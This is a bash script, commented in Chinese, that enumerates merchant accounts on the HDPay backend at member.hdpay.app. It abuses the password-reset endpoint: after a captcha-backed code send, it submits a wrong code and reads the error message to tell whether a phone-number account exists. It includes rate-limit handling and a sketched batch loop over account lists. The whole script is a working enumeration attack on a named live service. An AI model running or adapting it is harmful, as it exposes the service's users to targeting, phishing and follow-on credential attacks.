#!/usr/bin/env bash
# HDPay 商户后台 member.hdpay.app —— 口令重置链账号存在性 oracle
# 判据: reset/password 错误码 → 「验证码不正确」=账号存在 /「验证码已过期」=不存在
# 前置: 已解好图形码（每账号一次新的 code+codeKey）；相邻两次 reset/password 间隔 >=65s
# 用法:
#   CAPTCHA=<4位答案> CODEKEY=<uuid> ./hdpay_merchapi_reset_oracle.sh 13888888888
# 只做存在性判定，不发真实重置、不做口令复用。

set -u
HOST="${HOST:-member.hdpay.app}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
ACC="${1:?usage: CAPTCHA=xxxx CODEKEY=uuid $0 <account>}"
CAPTCHA="${CAPTCHA:?need CAPTCHA}"
CODEKEY="${CODEKEY:?need CODEKEY}"

# ---------- 0) 通道阴性对照：/merchApi 前缀必须匿名可达并返回应用层 JSON ----------
echo '[ctr] GET /merchApi/system/home/mustPromotionCode'
curl -s --noproxy '*' -A "$UA" -w '\n%{http_code}\n' \
  "https://$HOST/merchApi/system/home/mustPromotionCode"
# 期望 {"code":200,"data":"false","message":"获取成功"} + 200；否则先修通道（代理/边缘挑战页）

# ---------- 1) 触发发码（存在/不存在都回 SUCCESS，这一步不判别）----------
echo "[send] $ACC"
curl -s --noproxy '*' -A "$UA" -w '\n%{http_code}\n' \
  "https://$HOST/merchApi/system/home/reset/send/$ACC?code=$CAPTCHA&codeKey=$CODEKEY"

# ---------- 2) 用错误码探测码是否存在 ----------
sleep 1
echo "[probe] reset/password with wrong code"
R=$(curl -s --noproxy '*' -A "$UA" -X POST \
  "https://$HOST/merchApi/system/home/reset/password" \
  --data-urlencode "account=$ACC" \
  --data-urlencode 'code=000000' \
  --data-urlencode 'password=x' \
  -w '\n%{http_code}')
echo "$R"

case "$R" in
  *验证码不正确*)   echo "VERDICT=EXISTS" ;;      # 码已生成 -> 账号存在（且可送达）
  *验证码已过期*)   echo "VERDICT=NOT_EXISTS" ;;  # 从未生成码 -> 不存在/不可达
  *超速*)           echo "VERDICT=RATE_LIMITED (等 >=65s 重试，不算阴性)" ;;
  *无效账号*)       echo "VERDICT=EXISTS (阳性对照：提交了正确码)" ;;
  *)                echo "VERDICT=UNKNOWN (查图形码是否通过/通道是否被改写)" ;;
esac

# ---------- 换账号批量时 ----------
# for A in <account list>; do
#   CAPTCHA=$(solve captcha) CODEKEY=$(new uuid) ... ; sleep 65
# done